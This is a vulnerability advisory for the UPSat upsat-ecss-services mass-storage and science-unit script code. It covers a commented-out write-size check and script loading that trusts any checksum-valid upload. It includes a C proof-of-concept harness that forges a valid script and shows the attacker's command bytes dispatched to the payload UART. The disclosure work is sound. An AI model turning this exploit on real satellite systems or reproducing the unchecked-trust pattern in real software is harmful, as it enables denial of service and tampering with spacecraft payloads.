### Overview

- Vendor : Libre Space Foundation, UPSat project
- Product : upsat-ecss-services
- Version : master, commit 616003e
- Vulnerability Class : Improper Input Validation (CWE-20) and Download of Code Without Integrity Check (CWE-494)

### Description

A vulnerability was identified in the UPSat upsat-ecss-services mass-storage service. The script-upload write path of ST[15] takes the telecommand-declared length directly as the write length, and the single-write upper-bound check on `*size` against `_MAX_SS` is commented out, so the store function itself accepts a write beyond the `_MAX_SS` bound; over the ST[15] path the declared length is bounded by the extended packet framing, whose maximum application-data length is 2050 bytes, so a single frame can store up to 2047 bytes. The subsequent script load validates only that the stored length matches the declared script length and that the Fletcher checksum is correct; it performs no semantic or temporal validation of the script contents, and on a successful load it marks both the structural and logical validity flags true; the source comment states "we assume that scripts are logically valid". The loaded script is then parsed by `su_next_cmd` and dispatched to the science-unit UART. The consequence is a persisted timing-control injection: an attacker who can upload a script can drive the science-unit command sequence on an attacker-defined schedule. The execution surface is bounded by the 15-command `SU_*` whitelist, so the achievable effects are limited to whitelisted operations such as repeatedly power-cycling the science payload for denial of service, or misusing payload data channels.

### Vulnerability details

`services/mass_storage_service.c:353` onward — the store path takes the declared length straight from the packet and passes it to `mass_storage_storeFile`; the single-write upper-bound check is commented out:

```c
    *size = pkt->len - 3;
    mass_storage_storeFile(sid, 0, pkt->data + 3, size);   /* upper-bound check commented out */
```

A script slot must be empty before the upload: the same function calls `f_stat` and returns `SATRF_EXIST` when the file already exists (`services/mass_storage_service.c:394-395`).

`services/mass_storage_service.c:585-610` — the load validation checks length equality and the Fletcher checksum only; there is no content-semantic validation:

```c
    /* size == script_len  and  ((sum2 << 8) | sum1) == 0   (Fletcher checksum) */
```

`core/su_mnlp.c:273-311` — on a successful load the script is marked trusted immediately, with no logical validation (source comment: "we assume that scripts are logically valid"):

```c
    valid_str = true;
    valid_logi = true;
```

`core/su_mnlp.c:698` onward — `su_next_cmd` parses `cmd_id` against the 15-command whitelist and copies the attacker-supplied parameters verbatim into the command array, which is then dispatched to the SU UART by `su_cmd_handler` / `HAL_su_uart_tx`.

### PoC

Environment: Ubuntu host with gcc; the UPSat upsat-ecss-services source tree. The harness compiles the real mass-storage and `su_mnlp` code with an in-memory FatFs single-file shim and FreeRTOS stubs (`-ffunction-sections -Wl,--gc-sections`). The attached `poc/fatfs_shim.c` is the in-memory FatFs shim and the attached `poc/stubs.c` holds the FreeRTOS/HAL stubs; together they provide the link environment, and the main harness source is embedded below. Build inside the source tree so the relative include paths resolve.

Build and run:

```bash
cd <path-to-upsat-source-tree>
bash harness_p3/build_p3.sh          # expect BUILD_RC=0, outputs harness_p3/p3_chain1
./harness_p3/p3_chain1
```

`harness_p3/build_p3.sh`, attached as `poc/build_p3.sh`, compiles `harness_p3/main.c`, `harness_p3/fatfs_shim.c` and `harness_p3/stubs.c` together with the real target sources (`services/mass_storage_service.c`, `core/su_mnlp.c`).

The harness main runs four stages: (A) call the store function directly with a 3000-byte buffer to show the function has no internal cap; (B) store and load a 24-byte well-formed script (correct length + Fletcher checksum) to show it is trusted on load; (C) parse it to show the attacker-defined command is extracted; (D) dispatch it to the SU UART to show the attacker bytes leave on the wire; the source is `harness_p3/main.c`, attached as `poc/main.c`:

```c
#include <stdio.h>
#include <string.h>

#include "services.h"
#include "su_mnlp.h"

extern SAT_returnState mass_storage_storeFile(MS_sid sid, uint32_t file, uint8_t *buf, uint16_t *size);
extern void shim_reset(void);
extern unsigned int shim_len(void);

static void build_script(uint8_t *b, uint16_t *out_len) {
    memset(b, 0, 64);
    uint16_t L = 24;
    b[0] = (uint8_t)(L & 0xFF);
    b[1] = (uint8_t)(L >> 8);
    b[2] = 0; b[3] = 0; b[4] = 0; b[5] = 0;      /* start_time */
    b[6] = 0x11; b[7] = 0x22; b[8] = 0x33; b[9] = 0x44; /* file_sn */
    b[10] = 0x01;                                  /* sw_ver=1, su_id=0 */
    b[11] = 0x01;                                  /* script_type=1 */
    /* seq1: dt_sec=0, dt_min=0, cmd=SU_SCI(0x08), len=1, param=0xAA */
    b[12] = 0; b[13] = 0; b[14] = SU_SCI_CMD_ID; b[15] = 1; b[16] = 0xAA;
    /* EOT at 17 */
    b[17] = 0; b[18] = 0; b[19] = SU_OBC_EOT_CMD_ID; b[20] = 0;
    b[21] = 0;                                      /* pad */
    /* Fletcher: make sum1==sum2==0 (including the last two bytes) */
    uint16_t s1 = 0, s2 = 0;
    for (uint16_t i = 0; i < L - 2; i++) { s1 = (s1 + b[i]) % 255; s2 = (s2 + s1) % 255; }
    uint8_t c0 = (uint8_t)((255 - ((s1 + s2) % 255)) % 255);
    uint8_t c1 = (uint8_t)(s2 % 255);
    b[L - 2] = c0; b[L - 1] = c1;
    *out_len = L;
}

int main(void) {
    uint8_t script[64];
    uint16_t len = 0;
    build_script(script, &len);

    /* Stage A: storeFile has no upper-bound check (the *size < _MAX_SS guard is commented out) */
    shim_reset();
    {
        uint8_t big[3000];
        memset(big, 0x41, sizeof(big));
        uint16_t sz = 3000;
        SAT_returnState r = mass_storage_storeFile(SU_SCRIPT_1, 0, big, &sz);
        printf("A_STORE_3000 ret=%d written=%u\n", (int)r, shim_len());
    }

    /* Stage B: upload a structurally-valid attacker script -> trusted on load */
    shim_reset();
    {
        uint16_t sz = len;
        SAT_returnState r = mass_storage_storeFile(SU_SCRIPT_1, 0, script, &sz);
        printf("B_STORE ret=%d written=%u\n", (int)r, shim_len());
    }

    struct _MNLP_data *m = &MNLP_data;
    printf("B_VALID_STR=%u B_VALID_LOGI=%u\n",
           (unsigned)m->su_scripts[0].valid_str, (unsigned)m->su_scripts[0].valid_logi);
    printf("B_HDR len=%u start=%u sn=0x%08X sw=%u su=%u type=%u md=%u xsum=0x%04X\n",
           (unsigned)m->su_scripts[0].scr_header.script_len,
           (unsigned)m->su_scripts[0].scr_header.start_time,
           (unsigned)m->su_scripts[0].scr_header.file_sn,
           (unsigned)m->su_scripts[0].scr_header.sw_ver,
           (unsigned)m->su_scripts[0].scr_header.su_id,
           (unsigned)m->su_scripts[0].scr_header.script_type,
           (unsigned)m->su_scripts[0].scr_header.su_md,
           (unsigned)m->su_scripts[0].scr_header.xsum);

    /* Stage C: loaded buffer parsed into a telecommand sequence (attacker params go verbatim into command[]) */
    {
        science_unit_script_sequence seq;
        uint16_t ptr = 12;
        memset(&seq, 0, sizeof(seq));
        SAT_returnState r1 = su_next_cmd(m->su_scripts[0].file_load_buf, &seq, &ptr);
        printf("C_CMD1 ret=%d dt=%u/%u cmd=0x%02X len=%u p0=0x%02X ptr=%u\n",
               (int)r1, seq.dt_sec, seq.dt_min, seq.cmd_id, seq.len, seq.command[2], ptr);
        SAT_returnState r2 = su_next_cmd(m->su_scripts[0].file_load_buf, &seq, &ptr);
        printf("C_CMD2 ret=%d cmd=0x%02X ptr=%u\n", (int)r2, seq.cmd_id, ptr);
        SAT_returnState r3 = su_next_cmd(m->su_scripts[0].file_load_buf, &seq, &ptr);
        printf("C_CMD3 ret=%d (SATR_EOT=%d)\n", (int)r3, (int)SATR_EOT);
        /* Stage D: command dispatched to the SU UART (stub records the bytes) */
        memset(&seq, 0, sizeof(seq));
        ptr = 12;
        su_next_cmd(m->su_scripts[0].file_load_buf, &seq, &ptr);
        SAT_returnState rd = su_cmd_handler(&seq);
        printf("D_DISPATCH ret=%d\n", (int)rd);
    }
    return 0;
}
```

The output produced by calling the real target functions is shown in the screenshot in the Observation below.

### Observation

The first line of the screenshot is the run command, followed by the output of the harness as it calls the real `mass_storage_storeFile`, `su_next_cmd` and `su_cmd_handler` target code:

![1796480155375](image/mass_storage_script_trust/1796480155375.png)

The screenshot shows the target code accepting an oversized upload, accepting the attacker script as valid on load, and dispatching the attacker-defined command bytes to the science-unit UART.

### References

- https://github.com/librespacefoundation/upsat-ecss-services (UPSat upsat-ecss-services upstream)
